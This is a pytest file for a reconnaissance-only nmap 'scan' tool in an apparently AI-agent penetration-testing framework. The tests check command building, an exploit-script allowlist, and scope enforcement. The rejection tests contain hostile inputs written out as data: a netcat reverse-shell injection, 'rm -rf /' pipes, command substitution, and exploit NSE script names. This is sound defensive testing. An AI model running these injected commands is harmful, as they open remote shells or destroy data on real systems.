"""Tests for the reconnaissance-only `scan` tool (Phase 1, stage 1C).

The `scan` builder is a pure function: it validates structured parameters and returns
a safe nmap command string, or raises ValueError. That makes most tests driver- and
Docker-independent (they call the builder directly). The scope test goes through
ToolExecutor to prove the CENTRAL scope guardrail blocks an out-of-scope target before
anything is executed.
"""

import pytest

from exodus.core.scope import Scope, ScopeViolation
from exodus.core.tools.tool_executor import ToolExecutor
from exodus.plugins.core_tools.main import CoreToolsPlugin
from exodus.plugins.core_tools.scan import ALLOWED_SCRIPTS, scan


class TestScanBuildsAllowedScan:
    """scan builds a valid nmap command for permitted inputs."""

    def test_service_version_with_ports(self):
        cmd = scan(target="10.129.34.4", profile="service_version", ports="22,80,443")
        assert cmd == "nmap -sV -Pn -n -p 22,80,443 10.129.34.4"

    def test_default_scripts_uses_the_vetted_allowlist_not_sC(self):
        cmd = scan(target="10.129.34.4", profile="default_scripts")
        ### The perfil must NOT rely on nmap's `default` category (-sC); it uses the
        ### same hand-picked allowlist as the `scripts` param, sorted deterministically.
        assert "-sC" not in cmd
        expected_scripts = ",".join(sorted(ALLOWED_SCRIPTS))
        assert cmd == f"nmap -sV -Pn -n --script {expected_scripts} 10.129.34.4"

    def test_ports_all_sentinel_expands_to_dash(self):
        cmd = scan(target="10.10.10.5", profile="quick", ports="all")
        assert cmd == "nmap -T4 --open -Pn -n -p - 10.10.10.5"

    def test_explicit_scripts_subset(self):
        cmd = scan(target="host.example.com", profile="service_version",
                   scripts=["ssl-cert", "http-title"])
        assert cmd == "nmap -sV -Pn -n --script http-title,ssl-cert host.example.com"

    def test_every_allowlist_script_accepted(self):
        cmd = scan(target="10.0.0.1", profile="service_version",
                   scripts=sorted(ALLOWED_SCRIPTS))
        assert cmd.startswith("nmap ")
        assert cmd.endswith(" 10.0.0.1")


class TestScanRejectsExploitScripts:
    """scan refuses exploit/intrusive scripts and any --script-args vector."""

    def test_rejects_distcc_exploit_script(self):
        ### The exact NSE that executed `cmd=id` on the target in real runs.
        with pytest.raises(ValueError):
            scan(target="10.10.10.3", profile="service_version",
                 scripts=["distcc-cve2004-2687"])

    def test_rejects_any_intrusive_or_unknown_script(self):
        for bad in ["http-shellshock", "smb-brute", "vulners", "ftp-vsftpd-backdoor"]:
            with pytest.raises(ValueError):
                scan(target="10.10.10.3", profile="service_version", scripts=[bad])

    def test_cannot_smuggle_script_args(self):
        ### There is no --script-args parameter; trying to smuggle it as a "script"
        ### name is rejected because it is not in the allowlist.
        with pytest.raises(ValueError):
            scan(target="10.10.10.3", profile="service_version",
                 scripts=["distcc-cve2004-2687 --script-args=cmd=id"])

    def test_script_with_shell_metachars_rejected(self):
        with pytest.raises(ValueError):
            scan(target="10.10.10.3", profile="service_version",
                 scripts=["http-title; id"])


class TestScanValidatesTargetAgainstScope:
    """Syntactic host validation in the tool + central scope enforcement."""

    def test_malformed_target_rejected_by_builder(self):
        with pytest.raises(ValueError):
            scan(target="10.129.34.4; nc -e /bin/sh 10.10.10.1 4444",
                 profile="service_version")

    @pytest.mark.asyncio
    async def test_out_of_scope_target_blocked_centrally(self):
        executor = ToolExecutor()
        ### Grant the tool so permission does not short-circuit the scope check.
        executor.permissions = {"recon_agent": {"scan"}}
        executor.scope = Scope(allow=["10.10.10.0/24"], enforce=True)
        ### 192.168.x is outside the allow-list -> blocked BEFORE reaching any driver.
        with pytest.raises(ScopeViolation):
            await executor.execute(
                "scan",
                {"target": "192.168.1.50", "profile": "service_version"},
                agent_name="recon_agent",
            )


class TestScanRejectsFreeFormShell:
    """No parameter accepts a free-form shell string; nothing is built on bad input."""

    def test_target_command_substitution(self):
        with pytest.raises(ValueError):
            scan(target="$(id)", profile="service_version")

    def test_target_with_pipe(self):
        with pytest.raises(ValueError):
            scan(target="10.0.0.1 | rm -rf /", profile="service_version")

    def test_ports_injection(self):
        with pytest.raises(ValueError):
            scan(target="10.0.0.1", profile="service_version", ports="80; rm -rf /")

    def test_unknown_profile(self):
        with pytest.raises(ValueError):
            scan(target="10.0.0.1", profile="; id")

    def test_ports_conflict_with_udp_profile(self):
        with pytest.raises(ValueError):
            scan(target="10.0.0.1", profile="udp_top", ports="80")


class TestScanRegistration:
    """scan is registered via the plugin as a cli tool with a schema."""

    def test_registered_in_plugin(self):
        tools = CoreToolsPlugin.get_tools()
        assert "scan" in tools

    def test_is_cli_type_with_schema(self):
        tools = CoreToolsPlugin.get_tools()
        scan_tool = tools["scan"]
        assert scan_tool.tool_type == "cli"
        assert hasattr(scan_tool, "openai_tool_def")
        assert scan_tool.openai_tool_def["function"]["name"] == "scan"
